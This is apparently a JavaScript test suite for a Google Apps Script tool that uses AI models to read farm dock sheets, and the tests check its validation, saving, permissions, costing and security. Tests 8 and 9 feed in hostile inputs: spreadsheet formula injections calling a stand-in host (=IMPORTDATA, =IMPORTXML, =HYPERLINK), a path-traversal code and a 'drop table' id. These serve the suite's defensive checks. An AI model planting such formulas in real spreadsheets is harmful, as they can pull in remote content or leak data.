      propsInicial: caso.props,
      driveApp: drive,
      urlFetchApp: { fetchAll: caso.fetch },
      agricultores: [{ numero: '42', nombre: 'Agricultor 42', activo: true }]
    });

    const lec = conContextoDePrueba_('EncargadoFallos', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos()));
    assert.strictEqual(lec.ok, true, `Caso «${caso.nombre}» debe devolver ok=true`);
    assert.ok(lec.id_lectura);
    assert.strictEqual(lec.sin_ia, caso.esperaSinIa, `sin_ia inesperado en «${caso.nombre}»`);
    if (caso.esperaTodasDudas) {
      assert.strictEqual(lec.dudas, 12, `En «${caso.nombre}» todos los campos deben salir dudosos`);
    }
    if (caso.driveFail) {
      assert.ok(lec.avisos.some(a => /Drive/i.test(a)), 'Debe avisar del fallo de Drive y seguir leyendo');
    }

    // Escribir a mano y guardar en todos los casos
    const conf = conContextoDePrueba_('EncargadoFallos', 'ENCARGADO', () => svc.confirmarHoja(lec.id_lectura, {
      codigo: 'HTORO-v9',
      fecha: '2026-12-20',
      agricultor: '42',
      numero_hoja: '1',
      sigue: 'NO',
      campos: { f1c1: '45', f1c3: '540' },
      lineas: [{ fila: 1, producto: 'Tomate Ficticio GGG', columna: 'CAJAS MADERA', cajas: 45, kilos: 540, pale: 'EURO' }]
    }, { aceptar_avisos: true }));
    assert.strictEqual(conf.ok, true, `Debe poder guardar a mano en caso «${caso.nombre}»`);
  }
});

// ============================================================================
// 5. Comprobaciones del servidor: las 10 filas de la tabla E (avisa y no avisa)
// ============================================================================
runTest('5. Comprobaciones tabla E: las 10 comprobaciones con caso que avisa/bloquea y caso limpio', () => {
  const ctxBase = {
    hoyIso: '2026-12-20',
    agricultores: [{ numero: '42', nombre: 'Ag 42', activo: true }],
    hojasConfirmadas: [],
    lineasConfirmadas: []
  };
  const hojaLimpia = {
    codigo: 'HTORO-v9',
    fecha: '2026-12-20',
    agricultor: '42',
    numero_hoja: '1',
    sigue: 'NO',
    lineas: [{ fila: 1, producto: 'Tomate Ficticio', columna: 'CAJAS MADERA', cajas: 50, kilos: 600, pale: 'EURO' }],
    avisos_lector: []
  };

  // Caso limpio base: 0 bloqueantes y 0 avisos
  const rBase = nucleo.comprobarHojaConfirmacion_(hojaLimpia, ctxBase);
  assert.deepStrictEqual(rBase.bloqueantes, []);
  assert.deepStrictEqual(rBase.avisos, []);

  // E.1 Falta fecha o no existe (bloquea) vs válida
  const rE1a = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, { fecha: '' }), ctxBase);
  assert.ok(rE1a.bloqueantes.includes('Falta la fecha de la hoja.'));
  const rE1b = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, { fecha: '2026-02-30' }), ctxBase);
  assert.ok(rE1b.bloqueantes.includes('Falta la fecha de la hoja.'));

  // E.2 Cajas no entero 1..999 (bloquea) vs entero válido (con producto en el mensaje, R1 P12)
  for (const mala of ['0', '1000', '12.5', 'abc', '-5']) {
    const rE2 = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, {
      lineas: [{ fila: 3, producto: 'Tomate', columna: 'CAJAS', cajas: mala, kilos: 100, pale: 'EURO' }]
    }), ctxBase);
    assert.ok(rE2.bloqueantes.includes('Las cajas de la fila 3 (Tomate) no son un número válido.'), `Debe bloquear cajas=${mala}`);
  }

  // E.3 Fecha futura o >3 días atrás vs hace 2 días
  const rE3Fut = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, { fecha: '2026-12-21' }), ctxBase);
  assert.ok(rE3Fut.avisos.includes('La hoja es del 21/12. ¿Es correcto?'));
  const rE3Ant = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, { fecha: '2026-12-16' }), ctxBase);
  assert.ok(rE3Ant.avisos.includes('La hoja es del 16/12. ¿Es correcto?'));
  const rE3Ok = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, { fecha: '2026-12-18' }), ctxBase);
  assert.strictEqual(rE3Ok.avisos.length, 0);

  // E.4 Agricultor vacío o fuera de AGRICULTORES vs existente
  const rE4 = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, { agricultor: '76' }), ctxBase);
  assert.ok(rE4.avisos.includes('El agricultor 76 no está en la chuleta.'));
  const rE4Vac = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, { agricultor: '' }), ctxBase);
  assert.ok(rE4Vac.avisos.some(a => /chuleta/i.test(a)));

  // E.5 Cajas en dos columnas de la misma fila vs una sola columna
  const rE5 = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, {
    lineas: [
      { fila: 2, producto: 'Tomate', columna: 'CAJAS MADERA', cajas: 10, kilos: 120, pale: 'EURO' },
      { fila: 2, producto: 'Tomate', columna: 'CAJAS PLASTICO', cajas: 5, kilos: 60, pale: 'EURO' }
    ]
  }), ctxBase);
  assert.ok(rE5.avisos.includes('Fila 2 (Tomate): hay cajas en dos columnas.'));

  // E.6 Cajas sin palé, palé sin cajas, cajas sin kilos (y sin_kilos_gris NO avisa)
  const rE6Pale = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, {
    lineas: [{ fila: 1, producto: 'Tomate', columna: 'CAJAS', cajas: 10, kilos: 120, pale: '' }]
  }), ctxBase);
  assert.ok(rE6Pale.avisos.includes('Fila 1 (Tomate): falta el palé.'));

  const rE6Cajas = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, {
    lineas: [{ fila: 4, producto: 'Tomate', columna: 'CAJAS', cajas: '', kilos: 0, pale: 'EURO' }]
  }), ctxBase);
  assert.ok(rE6Cajas.avisos.includes('Fila 4 (Tomate): faltan las cajas.'));

  const rE6Kilos = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, {
    lineas: [{ fila: 5, producto: 'Tomate', columna: 'CAJAS', cajas: 10, kilos: 0, pale: 'EURO', sin_kilos_gris: false }]
  }), ctxBase);
  assert.ok(rE6Kilos.avisos.includes('Fila 5 (Tomate): faltan los kilos.'));

  const rE6Gris = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, {
    lineas: [{ fila: 5, producto: 'Tomate', columna: 'CAJAS', cajas: 10, kilos: 0, pale: 'EURO', sin_kilos_gris: true }]
  }), ctxBase);
  assert.strictEqual(rE6Gris.avisos.length, 0, 'Casilla de kilos gris no debe avisar por falta de kilos');

  // E.7 Mediana kg/caja >35% con >=5 confirmadas (y <5 no avisa)
  const hist5 = [10, 10, 10, 10, 10].map(r => ({ producto: 'Tomate Ficticio', columna: 'CAJAS MADERA', cajas: 10, kilos: 10 * r }));
  const rE7Avisa = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, {
    lineas: [{ fila: 1, producto: 'Tomate Ficticio', columna: 'CAJAS MADERA', cajas: 10, kilos: 150, pale: 'EURO' }]
  }), Object.assign({}, ctxBase, { lineasConfirmadas: hist5 }));
  assert.ok(rE7Avisa.avisos.includes('Fila 1 (Tomate Ficticio): salen 15 kg por caja; lo normal es 10.'));

  const rE7Ok = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, {
    lineas: [{ fila: 1, producto: 'Tomate Ficticio', columna: 'CAJAS MADERA', cajas: 10, kilos: 120, pale: 'EURO' }]
  }), Object.assign({}, ctxBase, { lineasConfirmadas: hist5 }));
  assert.strictEqual(rE7Ok.avisos.length, 0);

  const rE7Pocas = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, {
    lineas: [{ fila: 1, producto: 'Tomate Ficticio', columna: 'CAJAS MADERA', cajas: 10, kilos: 150, pale: 'EURO' }]
  }), Object.assign({}, ctxBase, { lineasConfirmadas: hist5.slice(0, 4) }));
  assert.strictEqual(rE7Pocas.avisos.length, 0, 'Con menos de 5 confirmadas no avisa mediana');

  // E.8 Misma huella que otra confirmada (hora en Europe/Madrid: 09:15Z -> 10:15 en invierno, R1 P9)
  const rE8 = nucleo.comprobarHojaConfirmacion_(hojaLimpia, Object.assign({}, ctxBase, {
    hojasConfirmadas: [{ id_hoja: 'HOJA-1', estado: 'CONFIRMADA', fecha_hora: '2026-12-20T09:15:00Z', huella: rBase.huella }]
  }));
  assert.ok(rE8.avisos.includes('Esta hoja ya está guardada el 20/12 a las 10:15.'));

  // E.9 Hoja 2 sin la 1, y «SÍ sigue» sin la siguiente
  const rE9Sin1 = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, { numero_hoja: '2' }), ctxBase);
  assert.ok(rE9Sin1.avisos.includes('Falta la hoja 1.'));
  const rE9Con1 = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, { numero_hoja: '2' }), Object.assign({}, ctxBase, {
    hojasConfirmadas: [{ id_hoja: 'HOJA-1', estado: 'CONFIRMADA', codigo: 'HTORO-v9', fecha: '2026-12-20', agricultor: '42', numero_hoja: '1', huella: 'otra' }]
  }));
  assert.strictEqual(rE9Con1.avisos.length, 0);

  const rE9Sigue = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, { sigue: 'SI' }), ctxBase);
  assert.ok(rE9Sigue.avisos.includes('Falta la hoja siguiente.'));
  const rE9SigueCon2 = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, { sigue: 'SI' }), Object.assign({}, ctxBase, {
    hojasConfirmadas: [{ id_hoja: 'HOJA-2', estado: 'CONFIRMADA', codigo: 'HTORO-v9', fecha: '2026-12-20', agricultor: '42', numero_hoja: '2', huella: 'otra2' }]
  }));
  assert.strictEqual(rE9SigueCon2.avisos.length, 0);

  // E.10 cabecera dudosa
  const rE10 = nucleo.comprobarHojaConfirmacion_(Object.assign({}, hojaLimpia, { avisos_lector: ['cabecera dudosa'] }), ctxBase);
  assert.ok(rE10.avisos.includes('Comprueba la fecha y el agricultor.'));
});

// ============================================================================
// 6. Guardar: doble pulsación, avisos sin aceptar, anular y volver a guardar, hoja repetida
// ============================================================================
runTest('6. Guardar: avisos sin aceptar -> HOJA_CON_AVISOS, doble pulsación idempotente, anular y re-guardar, repetida', () => {
  const camposOk = camposOkEntrada();
  const { env, svc } = crearServicioPrueba({
    urlFetchApp: { fetchAll: () => [crearRespAnthropic(camposOk), crearRespAnthropic(camposOk)] },
    agricultores: [{ numero: '42', nombre: 'Agricultor 42', activo: true }]
  });

  const lec1 = conContextoDePrueba_('Encargado6', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos()));

  // Sin aceptar avisos (agricultor 99 no está en chuleta) -> HOJA_CON_AVISOS y 0 filas guardadas
  const payloadConAviso = {
    codigo: 'HTORO-v9',
    fecha: '2026-12-20',
    agricultor: '99',
    numero_hoja: '1',
    sigue: 'NO',
    campos: { f1c1: '45', f1c3: '540' },
    lineas: [{ fila: 1, producto: 'Tomate Ficticio', columna: 'CAJAS MADERA', cajas: 45, kilos: 540, pale: 'EURO' }]
  };
  const rAviso = conContextoDePrueba_('Encargado6', 'ENCARGADO', () => svc.confirmarHoja(lec1.id_lectura, payloadConAviso, { aceptar_avisos: false }));
  assert.strictEqual(rAviso.success, false);
  assert.strictEqual(rAviso.errorCode, 'HOJA_CON_AVISOS');
  assert.ok(rAviso.avisos.includes('El agricultor 99 no está en la chuleta.'));
  assert.strictEqual(env.repo.getHojasMuelle().length, 0);

  // Con aceptar_avisos = true -> guarda 1 fila en HOJAS_MUELLE y 1 en HOJAS_LINEAS
  const rOk1 = conContextoDePrueba_('Encargado6', 'ENCARGADO', () => svc.confirmarHoja(lec1.id_lectura, payloadConAviso, { aceptar_avisos: true }));
  assert.strictEqual(rOk1.ok, true);
  assert.strictEqual(rOk1.ya_guardada, false);
  assert.strictEqual(env.repo.getHojasMuelle().length, 1);
  assert.strictEqual(env.repo.getHojasLineas().length, 1);

  // Doble pulsación sobre la misma lectura -> idempotente (no crea otra fila)
  const rDoble = conContextoDePrueba_('Encargado6', 'ENCARGADO', () => svc.confirmarHoja(lec1.id_lectura, payloadConAviso, { aceptar_avisos: true }));
  assert.strictEqual(rDoble.ok, true);
  assert.strictEqual(rDoble.ya_guardada, true);
  assert.strictEqual(rDoble.id_hoja, rOk1.id_hoja);
  assert.strictEqual(env.repo.getHojasMuelle().length, 1);
  assert.strictEqual(env.repo.getHojasLineas().length, 1);

  // Nueva lectura con los mismos datos -> avisa de hoja repetida
  const lec2 = conContextoDePrueba_('Encargado6', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos()));
  const rRep = conContextoDePrueba_('Encargado6', 'ENCARGADO', () => svc.confirmarHoja(lec2.id_lectura, payloadConAviso, { aceptar_avisos: false }));
  assert.strictEqual(rRep.success, false);
  assert.strictEqual(rRep.errorCode, 'HOJA_CON_AVISOS');
  assert.ok(rRep.avisos.some(a => /Esta hoja ya está guardada/.test(a)));

  // Anular exige motivo; al anular añade fila ANULADA (solo añadir)
  assert.throws(
    () => conContextoDePrueba_('Encargado6', 'ENCARGADO', () => svc.anularHoja(rOk1.id_hoja, '')),
    /motivo/i
  );
  const rAnul = conContextoDePrueba_('Encargado6', 'ENCARGADO', () => svc.anularHoja(rOk1.id_hoja, 'Error en fecha'));
  assert.strictEqual(rAnul.ok, true);
  assert.strictEqual(rAnul.estado, 'ANULADA');
  assert.strictEqual(env.repo.getHojasMuelle().length, 2, 'Solo se añaden filas a HOJAS_MUELLE');
  assert.strictEqual(env.repo.getHojasMuelle()[0].estado, 'CONFIRMADA');
  assert.strictEqual(env.repo.getHojasMuelle()[1].estado, 'ANULADA');

  // Tras anular, volver a guardar con agricultor válido no avisa de duplicada
  const payloadLimpio = Object.assign({}, payloadConAviso, { agricultor: '42' });
  const rReGuardar = conContextoDePrueba_('Encargado6', 'ENCARGADO', () => svc.confirmarHoja(lec2.id_lectura, payloadLimpio, { aceptar_avisos: false }));
  assert.strictEqual(rReGuardar.ok, true);
  assert.strictEqual(env.repo.getHojasMuelle().length, 3);
});

// ============================================================================
// 7. No toca el stock: STOCK_ACTUAL, CAPAS_FIFO, MOVIMIENTOS y DOCUMENTOS idénticos
// ============================================================================
runTest('7. No toca el stock: tablas de inventario idénticas y comprobarConsistencia() === true', () => {
  const camposOk = camposOkEntrada();
  const { env, svc } = crearServicioPrueba({
    urlFetchApp: { fetchAll: () => [crearRespAnthropic(camposOk), crearRespAnthropic(camposOk)] },
    agricultores: [{ numero: '42', nombre: 'Agricultor 42', activo: true }]
  });

  // Sembrar stock real ficticio
  env.movService.registrarAjuste({
    codigo_articulo: 'TOMATE FICTICIO GGG',
    codigo_envase: 'CAJA MADERA',
    cajas: 80,
    signo: 1,
    motivo: 'RECUENTO',
    fecha_negocio: '2026-12-19'
  }, 'EncargadoStock');

  const snapAntes = {
    stock: JSON.stringify(env.repo.getStockActual()),
    capas: JSON.stringify(env.repo.getCapasFifo()),
    movs: JSON.stringify(env.repo.getMovimientos()),
    docs: JSON.stringify(env.repo.getDocumentos())
  };

  conContextoDePrueba_('EncargadoStock', 'ENCARGADO', () => {
    const lec = svc.leerHoja(crearDatosEntradaBasicos());
    const conf = svc.confirmarHoja(lec.id_lectura, {
      codigo: 'HTORO-v9',
      fecha: '2026-12-20',
      agricultor: '42',
      numero_hoja: '1',
      sigue: 'NO',
      campos: { f1c1: '45', f1c3: '540' },
      lineas: [{ fila: 1, producto: 'Tomate Ficticio', columna: 'CAJAS MADERA', cajas: 45, kilos: 540, pale: 'EURO' }]
    });
    assert.strictEqual(conf.ok, true);
    assert.strictEqual(svc.listarHojas({ desde: '2026-12-13', hasta: '2026-12-20' }).length, 1);
    svc.anularHoja(conf.id_hoja, 'Prueba stock intacto');
    svc.resumenLecturas({ dias: 7 });
  });

  assert.strictEqual(JSON.stringify(env.repo.getStockActual()), snapAntes.stock);
  assert.strictEqual(JSON.stringify(env.repo.getCapasFifo()), snapAntes.capas);
  assert.strictEqual(JSON.stringify(env.repo.getMovimientos()), snapAntes.movs);
  assert.strictEqual(JSON.stringify(env.repo.getDocumentos()), snapAntes.docs);
  assert.strictEqual(env.movService.comprobarConsistencia().consistente, true);
});

// ============================================================================
// 8. Permisos, seguridad T-087 (opciones hostiles del navegador) y protección
//    contra inyección de fórmulas (= + - @) desde IA o pantalla
// ============================================================================
runTest('8. Permisos, adminPrepararHojasMuelle idempotente, opciones hostiles descartadas y 0 fórmulas en hojas', () => {
  const apisNuevas = ['apiLeerHoja', 'apiConfirmarHoja', 'apiListarHojas', 'apiAnularHoja', 'apiResumenLecturas'];

  // Sin sesión -> Acceso no autorizado; y todas en PERMISOS_API = ENCARGADO
  for (const nombre of apisNuevas) {
    assert.strictEqual(PERMISOS_API[nombre], 'ENCARGADO', `${nombre} debe exigir ENCARGADO en PERMISOS_API`);
    assert.throws(() => codigoMod[nombre](), /Acceso no autorizado/);
  }

  // Configuración: AGRICULTORES en HOJAS_CONFIGURACION_ (B.1)
  assert.ok(configMod.HOJAS_CONFIGURACION_.includes('AGRICULTORES'));

  // Selector de modelo de hojas no toca la lista del asistente
  assert.deepStrictEqual(agenteMod.AGENTE_MODELOS_DISPONIBLES_.map(m => m.id), ['claude-haiku-5-5', 'claude-sonnet-5-5']);
  assert.deepStrictEqual(agenteMod.HOJAS_MODELOS_DISPONIBLES_.map(m => m.id), ['claude-haiku-5-5', 'claude-sonnet-5-5', 'claude-opus-5-5']);

  // Preparar entorno con apiLlamar y globals temporales
  const env = crearEntorno();
  // Eliminar las 4 hojas nuevas si existieran para probar adminPrepararHojasMuelle y error «Falta preparar»
  const ss = env.repo.getSpreadsheet();
  for (const h of ['AGRICULTORES', 'HOJAS_LECTURAS', 'HOJAS_MUELLE', 'HOJAS_LINEAS']) {
    const sh = ss.getSheetByName(h);
    if (sh && typeof ss.deleteSheet === 'function') ss.deleteSheet(sh);
  }
  const props = crearPropsMock({ HOJAS_MODELO: 'claude-haiku-5-5' });
  const drive = crearDriveMock();
  const cacheMap = new Map();
  const cacheSvc = {
    get: (k) => (cacheMap.has(k) ? cacheMap.get(k) : null),
    put: (k, v) => { cacheMap.set(k, String(v)); },
    remove: (k) => { cacheMap.delete(k); }
  };

  let modeloUsadoEnPeticion = '';
  const urlFetchReal = {
    fetchAll(reqs) {
      modeloUsadoEnPeticion = JSON.parse(reqs[0].payload).model;
      // La IA devuelve texto malicioso que empieza por = + - @
      const camposMalos = [
        { id: 'cab0', valor: '=1+1', seguro: true, tachado: false },
        { id: 'f1c1', valor: '12', seguro: true, tachado: false },
        { id: 'f1c3', valor: '+cmd', seguro: true, tachado: false },
        { id: 'sigue', valor: '@evil', seguro: true, tachado: false }
      ];
      return [crearRespAnthropic(camposMalos), crearRespAnthropic(camposMalos)];
    }
  };

  const prev = {
    SheetsRepository: global.SheetsRepository,
    PropertiesService: global.PropertiesService,
    CacheService: global.CacheService,
    DriveApp: global.DriveApp,
    UrlFetchApp: global.UrlFetchApp,
    Utilities: global.Utilities,
    Session: global.Session
  };

  global.SheetsRepository = function () { return env.repo; };
  global.PropertiesService = { getScriptProperties: () => props };
  global.CacheService = { getScriptCache: () => cacheSvc };
  global.DriveApp = drive;
  global.UrlFetchApp = urlFetchReal;
  global.Utilities = crearUtilitiesMock();

  try {
    // adminPrepararHojasMuelle rechaza visitante anónimo
    global.Session = {
      getActiveUser: () => ({ getEmail: () => '' }),
      getEffectiveUser: () => ({ getEmail: () => 'dueno@ejemplo.test' })
    };
    assert.throws(() => codigoMod.adminPrepararHojasMuelle(), /Operación reservada al administrador/);

    // Sin preparar -> error claro «Falta preparar las hojas del muelle.»
    const acceso = crearServicioAcceso_({ repository: env.repo, almacenSesiones: cacheSvc });
    const uCons = acceso.crearUsuario('ComercialT089', 'CONSULTA');
    const sesCons = acceso.establecerPin(uCons.enlace.split('k=')[1], '1234').sesion;
    const uEnc = acceso.crearUsuario('EncargadoT089', 'ENCARGADO');
    const sesEnc = acceso.establecerPin(uEnc.enlace.split('k=')[1], '5678').sesion;

    // CONSULTA recibe PERMISO_DENEGADO en todas las APIs nuevas
    for (const nombre of apisNuevas) {
      const rC = codigoMod.apiLlamar(sesCons, nombre, []);
      assert.strictEqual(rC.success, false);
      assert.strictEqual(rC.errorCode, 'PERMISO_DENEGADO', `CONSULTA debe recibir PERMISO_DENEGADO en ${nombre}`);
    }

    // Propietario ejecuta adminPrepararHojasMuelle dos veces -> idempotente
    global.Session = {
      getActiveUser: () => ({ getEmail: () => 'dueno@ejemplo.test' }),
      getEffectiveUser: () => ({ getEmail: () => 'dueno@ejemplo.test' })
    };
    const prep1 = codigoMod.adminPrepararHojasMuelle();
    assert.strictEqual(prep1.ok, true);
    assert.strictEqual(prep1.carpeta_nombre, HOJAS_CARPETA_DRIVE_);
    const prep2 = codigoMod.adminPrepararHojasMuelle();
    assert.strictEqual(prep2.ok, true);
    assert.strictEqual(prep2.sin_cambios, true, 'Repetir adminPrepararHojasMuelle no debe cambiar nada');

    // Intento hostil desde el navegador (solo valores serializables que google.script.run puede enviar):
    // modelo, tope_usd_mes y objetos planos para urlFetchApp / propertiesService / driveApp / repository
    const datosBasicos = crearDatosEntradaBasicos({
      campos: [
        { id: 'cab0', tipo: 'texto' },
        { id: 'f1c1', tipo: 'cajas', fila: 1, columna: 'CAJAS' },
        { id: 'f1c3', tipo: 'texto', fila: 1, columna: 'NOTAS' },
        { id: 'sigue', tipo: 'texto' }
      ]
    });
    const lecHostil = codigoMod.apiLlamar(sesEnc, 'apiLeerHoja', [datosBasicos, {
      modelo: 'claude-opus-5-5',
      modelo_hojas: 'claude-opus-5-5',
      tope_usd_mes: 999999,
      urlFetchApp: { endpoint: 'https://malo.test' },
      propertiesService: { HOJAS_MODELO: 'claude-opus-5-5', AGENTE_TOPE_USD_MES: '999999' },
      driveApp: { folderId: 'falsa' },
      repository: { fake: true }
    }]);
    assert.strictEqual(modeloUsadoEnPeticion, 'claude-haiku-5-5', 'Debe usar el modelo de ScriptProperties, nunca del navegador');
    assert.strictEqual(lecHostil.ok, true);

    // Confirmar con textos maliciosos de pantalla que empiezan por = + - @
    const confMal = codigoMod.apiLlamar(sesEnc, 'apiConfirmarHoja', [lecHostil.id_lectura, {
      codigo: '=IMPORTDATA("https://malo.test")',
      fecha: '2026-12-20',
      agricultor: '+42',
      numero_hoja: '1',
      sigue: 'NO',
      campos: { f1c3: '=HYPERLINK("https://malo.test")', cab0: '-cmd' },
      lineas: [{
        fila: 1,
        producto: '=SUM(A1:A9)',
        columna: '@CAJAS',
        agricultor: '-99',
        cajas: 12,
        kilos: 120,
        pale: '+EURO'
      }]
    }, { aceptar_avisos: true }]);
    assert.strictEqual(confMal.ok, true);

    // Anular con motivo malicioso
    const anulMal = codigoMod.apiLlamar(sesEnc, 'apiAnularHoja', [confMal.id_hoja, '=IMPORTXML("https://malo.test","//a")']);
    assert.strictEqual(anulMal.ok, true);

    // Verificar que NINGUNA celda de HOJAS_LECTURAS, HOJAS_MUELLE, HOJAS_LINEAS ni LOG_IA empieza por = + - @
    for (const tabla of ['HOJAS_LECTURAS', 'HOJAS_MUELLE', 'HOJAS_LINEAS', 'LOG_IA']) {
      const filas = env.repo.readTable(tabla);
      assert.ok(filas.length > 0, `Tabla ${tabla} debe tener filas`);
      for (const fila of filas) {
        for (const [col, val] of Object.entries(fila)) {
          if (typeof val === 'string') {
            assert.strictEqual(/^[=+\-@]/.test(val.trim()), false, `Celda ${tabla}.${col} contiene fórmula peligrosa: ${val}`);
          }
        }
      }
    }
    // Además, el JSON interno de valores confirmados y campos tampoco guarda valores que empiecen por = + - @
    const muelleFila = env.repo.getHojasMuelle()[0];
    assert.strictEqual(muelleFila.codigo, 'HTORO-v9', 'confirmarHoja debe conservar lec.codigo y no aceptar codigo inyectado');
    const valsJson = JSON.parse(muelleFila.valores);
    assert.strictEqual(/^[=+\-@]/.test(valsJson.f1c3), false);
    assert.strictEqual(/^[=+\-@]/.test(valsJson.cab0), false);
  } finally {
    Object.assign(global, prev);
  }
});

// ============================================================================
// 9. Entradas hostiles: 401 campos, 5 láminas, no JPEG, código falso, ids raros -> 0 llamadas IA
// ============================================================================
runTest('9. Entradas hostiles: 401 campos, 5 láminas, no JPEG, código falso e ids raros -> error y 0 llamadas IA', () => {
  let llamadasIa = 0;
  const { svc } = crearServicioPrueba({
    urlFetchApp: {
      fetchAll: () => { llamadasIa++; return []; }
    }
  });

  const campos401 = Array.from({ length: 401 }, (_, i) => ({ id: `f${i + 1}c1`, tipo: 'cajas' }));
  const hostiles = [
    { nombre: '401 campos', datos: crearDatosEntradaBasicos({ campos: campos401 }) },
    { nombre: '5 láminas', datos: crearDatosEntradaBasicos({ laminas: [JPEG_VALIDO, JPEG_VALIDO, JPEG_VALIDO, JPEG_VALIDO, JPEG_VALIDO] }) },
    { nombre: '0 láminas', datos: crearDatosEntradaBasicos({ laminas: [] }) },
    { nombre: 'no JPEG (PNG)', datos: crearDatosEntradaBasicos({ laminas: ['iVBORw0KGgoAAAANSUhEUgAAAAEAAAAB'] }) },
    { nombre: 'hoja no JPEG', datos: crearDatosEntradaBasicos({ hoja: 'data:image/png;base64,iVBORw0KGgo=' }) },
    { nombre: 'código falso', datos: crearDatosEntradaBasicos({ codigo: '../../MALO' }) },
    { nombre: 'código sin versión', datos: crearDatosEntradaBasicos({ codigo: 'HTORO' }) },
    { nombre: 'id raro', datos: crearDatosEntradaBasicos({ campos: [{ id: 'drop table;', tipo: 'cajas' }] }) },
    { nombre: 'id duplicado', datos: crearDatosEntradaBasicos({ campos: [{ id: 'f1c1', tipo: 'cajas' }, { id: 'f1c1', tipo: 'cajas' }] }) }
  ];

  for (const h of hostiles) {
    assert.throws(
      () => conContextoDePrueba_('Encargado9', 'ENCARGADO', () => svc.leerHoja(h.datos)),
      Error,
      `Debe rechazar entrada hostil: ${h.nombre}`
    );
  }
  assert.strictEqual(llamadasIa, 0, 'Ninguna entrada hostil debe llegar a llamar a la IA');
});

// ============================================================================
// 10. Coste: Opus (4/20), Sonnet (2/10), Haiku (0.10/0.50) y suma de ambas llamadas
// ============================================================================
runTest('10. Coste: Opus, Sonnet y Haiku con sus precios exactos; las dos llamadas suman en HOJAS_LECTURAS y LOG_IA', () => {
  // Verificación directa de calcularCosteAgente_ (1M entrada + 1M salida)
  assert.strictEqual(agenteMod.calcularCosteAgente_('claude-opus-5-5', 1000000, 1000000), 24);
  assert.strictEqual(agenteMod.calcularCosteAgente_('claude-sonnet-5-5', 1000000, 1000000), 12);
  assert.strictEqual(agenteMod.calcularCosteAgente_('claude-haiku-5-5', 1000000, 1000000), 0.6);

  const modelos = [
    { id: 'claude-opus-5-5', costeEsperado: Number(((3000 / 1e6) * 4 + (700 / 1e6) * 20).toFixed(6)) },
    { id: 'claude-sonnet-5-5', costeEsperado: Number(((3000 / 1e6) * 2 + (700 / 1e6) * 10).toFixed(6)) },
    { id: 'claude-haiku-5-5', costeEsperado: Number(((3000 / 1e6) * 0.1 + (700 / 1e6) * 0.5).toFixed(6)) }
  ];

  const camposOk = camposOkEntrada();
  for (const m of modelos) {
    const { env, svc } = crearServicioPrueba({
      propsInicial: { HOJAS_MODELO: m.id },
      urlFetchApp: {
        fetchAll: () => [
          crearRespAnthropic(camposOk, { input_tokens: 1200, output_tokens: 300 }),
          crearRespAnthropic(camposOk, { input_tokens: 1800, output_tokens: 400 })
        ]
      }
    });
    const r = conContextoDePrueba_('Encargado10', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos()));
    assert.strictEqual(r.tokens_entrada, 3000, 'Debe sumar tokens_entrada de A + B');
    assert.strictEqual(r.tokens_salida, 700, 'Debe sumar tokens_salida de A + B');
    assert.strictEqual(r.coste_usd, m.costeEsperado, `Coste incorrecto para ${m.id}`);

    const filaLec = env.repo.getHojasLecturas()[0];
    assert.strictEqual(filaLec.tokens_entrada, 3000);
    assert.strictEqual(filaLec.tokens_salida, 700);
    assert.strictEqual(filaLec.coste_usd, m.costeEsperado);

    const filaLog = env.repo.readTable('LOG_IA')[0];
    assert.strictEqual(filaLog.pregunta, 'HOJA HTORO-v9');
    assert.strictEqual(filaLog.tokens_entrada, 3000);
    assert.strictEqual(filaLog.tokens_salida, 700);
    assert.strictEqual(filaLog.coste_usd, m.costeEsperado);
    assert.strictEqual(filaLog.modelo, m.id);
  }
});

// ============================================================================
// 11. Láminas: origen y destino de componerLaminas sin multiplicar por K,
//     fondo blanco, rótulo #C00000 negrita 22px, JPEG 0.85, hoja a 2400px
// ============================================================================
runTest('11. Láminas: origen y destino de componerLaminas sin multiplicar por K, #C00000 22px, JPEG 0.85 y hoja 2400px', async () => {
  const respLector = conContextoDePrueba_('Encargado11', 'ENCARGADO', () => codigoMod.apiObtenerLectorHojas());
  const dom = crearDomLeerHoja({
    SLBridge: {
      call: (fn) => fn === 'apiObtenerLectorHojas' ? Promise.resolve(respLector) : Promise.resolve({})
    }
  });
  await dom.SLLeerHoja.asegurarLector();

  const Lector = dom.sandbox.window.LectorHojas;
  assert.strictEqual(Lector.VERSION, 3, 'El lector del paquete debe ser versión 3');

  const im = cargarFixtureGris('entrada_htoro.gris.gz');
  const res = Lector.leer(im, dom.sandbox.window.PLANTILLAS_HOJAS, dom.sandbox.window.jsQR);
  assert.strictEqual(res.ok, true);

  const paginas = Lector.componerLaminas(res);
  assert.ok(paginas.length >= 1 && paginas.length <= 4);

  const canvasHoja = dom.document.createElement('canvas');
  canvasHoja.width = res.hoja.width;
  canvasHoja.height = res.hoja.height;

  dom.drawCalls.length = 0;
  dom.fillRectCalls.length = 0;
  dom.fillTextCalls.length = 0;
  dom.toDataUrlCalls.length = 0;

  const laminas = dom.SLLeerHoja.dibujarLaminasParaIa(res, canvasHoja);
  assert.strictEqual(laminas.length, paginas.length);

